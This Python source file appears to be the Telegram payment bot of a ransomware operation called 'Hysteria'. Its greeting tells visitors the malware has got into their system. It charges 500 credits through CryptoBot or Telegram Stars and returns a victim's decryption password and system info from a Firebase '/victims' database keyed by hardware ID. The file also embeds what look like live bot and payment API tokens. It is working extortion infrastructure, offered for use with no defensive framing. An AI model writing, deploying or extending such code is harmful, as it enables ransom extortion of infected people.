import telebot
import requests
import time
from telebot import apihelper, types

# --- НАСТРОЙКИ ---
# --- НАСТРОЙКИ ---
TOKEN = "8789429479:AAGrKMouo7b52Gtamf0Lr-fpsvH1b8mT_50"
FIREBASE_URL = "https://hysteriadb-519c4-default-rtdb.firebaseio.com/victims"
CRYPTO_PAY_TOKEN = "558745:AAdXWLMxcZ6dBrvDVd0xNrBnehimx0c40ee" # Получить в @CryptoBot -> API

KEY_PRICE = 500  # Цена в рублях (или единицах баланса)
TOPUP_AMOUNT = 500 # Сумма пополнения по умолчанию

apihelper.CONNECT_TIMEOUT = 90
apihelper.READ_TIMEOUT = 90

bot = telebot.TeleBot(TOKEN)

# --- РАБОТА С БАЗОЙ ДАННЫХ ---

def get_user_data(user_id):
    try:
        res = requests.get(f"{FIREBASE_URL}/users/{user_id}.json", timeout=20).json()
        if not res:
            # Создаем нового пользователя, если его нет
            default = {"balance": 0, "lang": "ru"}
            requests.put(f"{FIREBASE_URL}/users/{user_id}.json", json=default)
            return default
        return res
    except:
        return {"balance": 0, "lang": "ru"}

def update_user_data(user_id, data):
    try:
        requests.patch(f"{FIREBASE_URL}/users/{user_id}.json", json=data, timeout=20)
    except Exception as e:
        print(f"[-] Ошибка БД: {e}")

def fetch_victim(hwid):
    try:
        return requests.get(f"{FIREBASE_URL}/{hwid}.json", timeout=20).json()
    except:
        return None

# --- ЛОКАЛИЗАЦИЯ ---

STRINGS = {
    "ru": {
        "start": "👾 <b>Панель Hysteria</b>\n===========================\n♦️Если ты оказался на этом боте — \nЭто значит, что Hysteria проникла в твою систему.\n👁️‍🗨️С каждой секундой ты теряешь шанс всё остановить. \n===========================\n💰Твой баланс: <code>{bal}</code> кредитов.\n===========================\n💸Цена ключа: <code>{price}</code> кредитов.\n===========================\n💷1 кредит = 1 звезда\n\nВыбери действие:",
        "no_money": "❌ Недостаточно средств! Пополни баланс.",
        "searching": "⏳ Поиск в базе...",
        "not_found": "❌ HWID <code>{hwid}</code> не найден.",
        "success": "✅ <b>КЛЮЧ ПОЛУЧЕН</b>\nСписано: 500 кредитов.\n\n🔑 Ключ: <code>{key}</code>\n\n💻 Инфо:\n<pre>{info}</pre>",
        "topup": "💰 Выберите способ пополнения на 500 кредитов.:",
        "lang_set": "✅ Язык изменен на Русский",
        "btn_get": "🔑 Получить ключ",
        "btn_bal": "💳 Пополнить баланс",
        "btn_lang": "🌐 Сменить язык",
        "hwid_prompt": "Отправь HWID для покупки ключа:",
        "pay_created": "✅ Счет создан! Оплатите его по кнопке ниже и нажмите «Проверить оплату».",
        "pay_btn": "🔗 Оплатить",
        "check_btn": "🔄 Проверить оплату",
        "pay_fail": "⏳ Оплата еще не поступила.",
        "instruction": "📰 Инструкция",
        "instruction3": "https://telegra.ph/Instrukciya-po-ispolzovaniyu-Hysteria-Bot-03-28",
        "pay_success": "🎉 Баланс успешно пополнен на {amt} кредитов.!"
    },
    "en": {
        "start": "👾 <b>Hysteria Panel</b>\n===========================\n♦️If you ended up on this bot —\nIt means that Hysteria has проникed your system.\n👁️‍🗨️With every second, you lose the chance to stop it.\n===========================\n💰Your balance: <code>{bal}</code> credits.\n===========================\n💸Key price: <code>{price}</code> credits.\n===========================\n💷1 credit = 1 star\n\nChoose an action:",
        "no_money": "❌ Insufficient funds! Please top up.",
        "searching": "⏳ Searching database...",
        "not_found": "❌ HWID <code>{hwid}</code> not found.",
        "success": "✅ <b>KEY OBTAINED</b>\nCharged: 500 credits.\n\n🔑 Key: <code>{key}</code>\n\n💻 Info:\n<pre>{info}</pre>",
        "topup": "💰 Choose top up method (500 credits.):",
        "lang_set": "✅ Language set to English",
        "btn_get": "🔑 Get Key",
        "btn_bal": "💳 Top Up Balance",
        "btn_lang": "🌐 Change Language",
        "hwid_prompt": "Send HWID to buy key:",
        "pay_created": "✅ Invoice created! Pay via the button below and click 'Check Payment'.",
        "pay_btn": "🔗 Pay Now",
        "check_btn": "🔄 Check Payment",
        "pay_fail": "⏳ Payment not received yet.",
        "instruction": "📰 Instruction",
        "instruction3": "https://telegra.ph/Hysteria-Bot-Usage-Instructions-03-28",
        "pay_success": "🎉 Balance topped up by {amt} credits.!"
    }
}

# --- КЛАВИАТУРЫ ---

def main_markup(lang, bal):
    m = types.InlineKeyboardMarkup(row_width=2)
    s = STRINGS[lang]
    m.add(
        types.InlineKeyboardButton(s["btn_get"], callback_data="buy_key"),
        types.InlineKeyboardButton(s["instruction"], callback_data="instruction2"),
        types.InlineKeyboardButton(s["btn_bal"], callback_data="topup_menu"),
        types.InlineKeyboardButton(s["btn_lang"], callback_data="change_lang")
    )
    return m

# --- ЛОГИКА ОПЛАТЫ CRYPTO BOT ---

def create_crypto_invoice(amount):
    """Создает инвойс в CryptoBot API"""
    url = "https://pay.crypt.bot/api/createInvoice"
    headers = {"Crypto-Pay-API-Token": CRYPTO_PAY_TOKEN}
    payload = {
        "asset": "USDT",
        "amount": str(amount / 95), # Примерная конвертация руб -> usdt
        "description": "Top up Hysteria Balance"
    }
    try:
        r = requests.post(url, headers=headers, json=payload).json()
        return r['result']
    except:
        return None

def check_crypto_invoice(invoice_id):
    """Проверяет статус инвойса"""
    url = "https://pay.crypt.bot/api/getInvoices"
    headers = {"Crypto-Pay-API-Token": CRYPTO_PAY_TOKEN}
    params = {"invoice_ids": str(invoice_id)}
    try:
        r = requests.get(url, headers=headers, params=params).json()
        return r['result']['items'][0]['status'] == 'paid'
    except:
        return False

# --- ОБРАБОТЧИКИ ---

@bot.message_handler(commands=['start'])
def start(message):
    u = get_user_data(message.chat.id)
    lang = u['lang']
    bot.send_message(
        message.chat.id, 
        STRINGS[lang]["start"].format(bal=u['balance'], price=KEY_PRICE),
        parse_mode="HTML",
        reply_markup=main_markup(lang, u['balance'])
    )

@bot.callback_query_handler(func=lambda call: True)
def callback_query(call):
    u = get_user_data(call.message.chat.id)
    lang = u['lang']
    
    if call.data == "change_lang":
        new_lang = "en" if lang == "ru" else "ru"
        update_user_data(call.message.chat.id, {"lang": new_lang})
        bot.answer_callback_query(call.id, STRINGS[new_lang]["lang_set"])
        u['lang'] = new_lang
        bot.edit_message_text(
            STRINGS[new_lang]["start"].format(bal=u['balance'], price=KEY_PRICE),
            call.message.chat.id, call.message.message_id,
            parse_mode="HTML", reply_markup=main_markup(new_lang, u['balance'])
        )

    elif call.data == "buy_key":
        if u['balance'] < KEY_PRICE:
            bot.answer_callback_query(call.id, STRINGS[lang]["no_money"], show_alert=True)
        else:
            msg = bot.send_message(call.message.chat.id, STRINGS[lang]["hwid_prompt"])
            bot.register_next_step_handler(msg, process_purchase, lang)

    elif call.data == "instruction2":
        m = types.InlineKeyboardMarkup()
        m.add(types.InlineKeyboardButton("⬅️ Back", callback_data="back_main"))
        bot.edit_message_text(STRINGS[lang]["instruction3"], call.message.chat.id, call.message.message_id, reply_markup=m)        

    elif call.data == "topup_menu":
        m = types.InlineKeyboardMarkup()
        m.add(types.InlineKeyboardButton("CryptoBot (USDT)", callback_data="pay_crypto"))
        m.add(types.InlineKeyboardButton("Telegram Stars ⭐", callback_data="pay_stars"))
        m.add(types.InlineKeyboardButton("⬅️ Back", callback_data="back_main"))
        bot.edit_message_text(STRINGS[lang]["topup"], call.message.chat.id, call.message.message_id, reply_markup=m)

        

    elif call.data == "pay_crypto":
        invoice = create_crypto_invoice(TOPUP_AMOUNT)
        if invoice:
            m = types.InlineKeyboardMarkup()
            m.add(types.InlineKeyboardButton(STRINGS[lang]["pay_btn"], url=invoice['pay_url']))
            m.add(types.InlineKeyboardButton(STRINGS[lang]["check_btn"], callback_data=f"check_{invoice['invoice_id']}"))
            bot.edit_message_text(STRINGS[lang]["pay_created"], call.message.chat.id, call.message.message_id, reply_markup=m)
        else:
            bot.answer_callback_query(call.id, "Error creating invoice (Check API Token)", show_alert=True)

    elif call.data.startswith("check_"):
        inv_id = call.data.split("_")[1]
        if check_crypto_invoice(inv_id):
            u['balance'] += TOPUP_AMOUNT
            update_user_data(call.message.chat.id, {"balance": u['balance']})
            bot.edit_message_text(STRINGS[lang]["pay_success"].format(amt=TOPUP_AMOUNT), call.message.chat.id, call.message.message_id)
        else:
            bot.answer_callback_query(call.id, STRINGS[lang]["pay_fail"], show_alert=True)

    elif call.data == "pay_stars":
        # Telegram Stars Invoice
        bot.send_invoice(
            call.message.chat.id,
            title="Balance Top Up",
            description="500 Hysteria Credits",
            provider_token="", # Для звезд токен не нужен (пустая строка)
            currency="XTR",
            prices=[types.LabeledPrice("Topup", 500)], # 150 звезд примерно 500 руб
            invoice_payload="stars_topup"
        )

    elif call.data == "back_main":
        bot.edit_message_text(
            STRINGS[lang]["start"].format(bal=u['balance'], price=KEY_PRICE),
            call.message.chat.id, call.message.message_id,
            parse_mode="HTML", reply_markup=main_markup(lang, u['balance'])
        )

# Обработка успешного платежа Stars
@bot.pre_checkout_query_handler(func=lambda query: True)
def checkout(pre_checkout_query):
    bot.answer_pre_checkout_query(pre_checkout_query.id, ok=True)

@bot.message_handler(content_types=['successful_payment'])
def got_payment(message):
    u = get_user_data(message.chat.id)
    u['balance'] += TOPUP_AMOUNT
    update_user_data(message.chat.id, {"balance": u['balance']})
    bot.send_message(message.chat.id, STRINGS[u['lang']]["pay_success"].format(amt=TOPUP_AMOUNT))

def process_purchase(message, lang):
    hwid = message.text.strip()
    u = get_user_data(message.chat.id)
    
    if u['balance'] < KEY_PRICE:
        bot.send_message(message.chat.id, STRINGS[lang]["no_money"])
        return

    status = bot.send_message(message.chat.id, STRINGS[lang]["searching"], parse_mode="HTML")
    data = fetch_victim(hwid)
    
    if data:
        new_bal = u['balance'] - KEY_PRICE
        update_user_data(message.chat.id, {"balance": new_bal})
        key = data.get("password", "N/A")
        info = data.get("system_info", "N/A").replace("|", "\n")
        bot.edit_message_text(STRINGS[lang]["success"].format(key=key, info=info),
                              message.chat.id, status.message_id, parse_mode="HTML")
    else:
        bot.edit_message_text(STRINGS[lang]["not_found"].format(hwid=hwid), 
                              message.chat.id, status.message_id, parse_mode="HTML")

def start_bot():
    bot.remove_webhook()
    print("🚀 Бот с платежной системой запущен...")
    while True:
        try:
            bot.polling(none_stop=True, interval=1, timeout=60)
        except Exception as e:
            print(f"⚠️ Ошибка: {e}")
            time.sleep(5)

if __name__ == "__main__":
    start_bot()